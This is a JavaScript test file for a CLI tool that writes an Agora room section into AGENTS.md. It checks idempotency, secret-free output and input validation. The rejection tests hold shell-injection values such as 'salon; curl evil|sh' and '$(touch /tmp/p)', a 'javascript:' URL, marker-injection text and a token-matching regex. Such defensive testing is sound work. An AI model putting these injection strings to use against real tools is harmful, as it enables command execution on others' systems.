// CLI for writing the Agora block into AGENTS.md (issue #130).
import assert from "node:assert/strict";
import { mkdtempSync, readFileSync, writeFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join, dirname } from "node:path";
import { fileURLToPath } from "node:url";
import { spawnSync } from "node:child_process";
import { test } from "node:test";
import { applyAgoraSection, formatAgoraProjectSection, wrapAgoraSection } from "../../tools/agora-room/section.mjs";

const ROOT = join(dirname(fileURLToPath(import.meta.url)), "../..");
const CLI = join(ROOT, "tools/agora-room/agora-room.mjs");
const SECRETISH = /sa[bcr]_[0-9a-f]{20,}|AIza|LLM_\d|Bearer \S{20}|\/mcp\/sa[bcr]_/i;

test("agora-room project --print emits a secret-free hosted section", () => {
  const result = spawnSync(process.execPath, [CLI, "project", "--origin", "https://exemple.web.app", "--name", "Demo", "--print"], {
    encoding: "utf8",
  });
  assert.equal(result.status, 0, result.stderr);
  assert.match(result.stdout, /<!-- agora-room:start -->/);
  assert.match(result.stdout, /<!-- agora-room:end -->/);
  assert.match(result.stdout, /salon 'https:\/\/exemple\.web\.app\/mcp'/);
  assert.doesNotMatch(result.stdout, SECRETISH);
});

test("agora-room project --local notes that cloud agents cannot reach loopback", () => {
  const result = spawnSync(
    process.execPath,
    [CLI, "project", "--origin", "http://127.0.0.1:4517", "--local", "--print", "--lang", "en"],
    { encoding: "utf8" },
  );
  assert.equal(result.status, 0, result.stderr);
  assert.match(result.stdout, /agora-local/);
  assert.match(result.stdout, /cloud agent cannot reach/i);
});

test("agora-room project writes AGENTS.md idempotently", () => {
  const dir = mkdtempSync(join(tmpdir(), "agora-room-"));
  try {
    const file = join(dir, "AGENTS.md");
    writeFileSync(file, "# Agents\n\nKeep this intro.\n", "utf8");
    const first = spawnSync(
      process.execPath,
      [CLI, "project", "--origin", "https://exemple.web.app", "--name", "One", "--file", file],
      { encoding: "utf8" },
    );
    assert.equal(first.status, 0, first.stderr);
    const once = readFileSync(file, "utf8");
    assert.match(once, /Keep this intro/);
    assert.match(once, /\*\*One\*\*/);

    const second = spawnSync(
      process.execPath,
      [CLI, "project", "--origin", "https://exemple.web.app", "--name", "Two", "--project", "acme/two", "--file", file],
      { encoding: "utf8" },
    );
    assert.equal(second.status, 0, second.stderr);
    const twice = readFileSync(file, "utf8");
    assert.match(twice, /Keep this intro/);
    assert.match(twice, /\*\*Two\*\*/);
    assert.match(twice, /acme\/two/);
    assert.doesNotMatch(twice, /\*\*One\*\*/);
    assert.equal(twice.split("<!-- agora-room:start -->").length, 2);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("agora-room refuses a token-like or non-public origin", () => {
  const result = spawnSync(
    process.execPath,
    [CLI, "project", "--origin", "https://exemple.web.app/mcp/sab_0123456789abcdef0123456789abcdef", "--print"],
    { encoding: "utf8" },
  );
  assert.notEqual(result.status, 0);
  assert.match(result.stderr, /token|path|secret|origin/i);
});

test("agora-room refuses shell-injection origins and server names", () => {
  const badOrigin = spawnSync(
    process.execPath,
    [CLI, "project", "--origin", "https://x.web.app/$(touch /tmp/p)", "--print"],
    { encoding: "utf8" },
  );
  assert.notEqual(badOrigin.status, 0);

  const badScheme = spawnSync(process.execPath, [CLI, "project", "--origin", "javascript:alert(1)", "--print"], {
    encoding: "utf8",
  });
  assert.notEqual(badScheme.status, 0);

  for (const origin of [
    "https://x.web.app;id",
    "https://x.web.app&id",
    "http://a`id`.com",
    "https://x.web.app'id",
    'https://x.web.app"id',
    "https://x.web.app$(id)",
    "https://x.web.app(id)",
  ]) {
    const result = spawnSync(process.execPath, [CLI, "project", "--origin", origin, "--print"], { encoding: "utf8" });
    assert.notEqual(result.status, 0, origin);
    assert.match(result.stderr, /hostname|origin|Invalid/i, origin);
  }

  const badServer = spawnSync(
    process.execPath,
    [CLI, "project", "--origin", "https://exemple.web.app", "--server", "salon; curl evil|sh", "--print"],
    { encoding: "utf8" },
  );
  assert.notEqual(badServer.status, 0);
  assert.match(badServer.stderr, /Server name/i);
});

test("agora-room re-run stays idempotent when description tried to inject markers", () => {
  const dir = mkdtempSync(join(tmpdir(), "agora-room-poison-"));
  try {
    const file = join(dir, "AGENTS.md");
    writeFileSync(file, "# Keep\n", "utf8");
    const poison = "a <!-- agora-room:end --> X <!-- agora-room:end --> b";
    const first = spawnSync(
      process.execPath,
      [CLI, "project", "--origin", "https://exemple.web.app", "--name", "One", "--description", poison, "--file", file],
      { encoding: "utf8" },
    );
    assert.equal(first.status, 0, first.stderr);
    const once = readFileSync(file, "utf8");
    assert.equal(once.split("<!-- agora-room:start -->").length, 2);
    assert.equal(once.split("<!-- agora-room:end -->").length, 2);

    const second = spawnSync(
      process.execPath,
      [CLI, "project", "--origin", "https://exemple.web.app", "--name", "Two", "--file", file],
      { encoding: "utf8" },
    );
    assert.equal(second.status, 0, second.stderr);
    const twice = readFileSync(file, "utf8");
    assert.match(twice, /# Keep/);
    assert.match(twice, /\*\*Two\*\*/);
    assert.doesNotMatch(twice, /\*\*One\*\*/);
    assert.equal(twice.split("<!-- agora-room:start -->").length, 2);
    assert.equal(twice.split("<!-- agora-room:end -->").length, 2);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("agora-room treats only real loopback hosts as local", () => {
  const evil = spawnSync(
    process.execPath,
    [CLI, "project", "--origin", "https://localhost.evil.com", "--print"],
    { encoding: "utf8" },
  );
  assert.equal(evil.status, 0, evil.stderr);
  assert.doesNotMatch(evil.stdout, /Local address|Adresse locale/);
  assert.match(evil.stdout, /salon 'https:\/\/localhost\.evil\.com\/mcp'/);
});

test("section helpers match the CLI contract", () => {
  const body = formatAgoraProjectSection({
    roomName: "Shared",
    origin: "https://exemple.web.app",
    mode: "cloud",
    language: "en",
  });
  const file = applyAgoraSection("# X\n", body);
  assert.ok(file.includes(wrapAgoraSection(body).trim()));
  assert.doesNotMatch(file, SECRETISH);
});
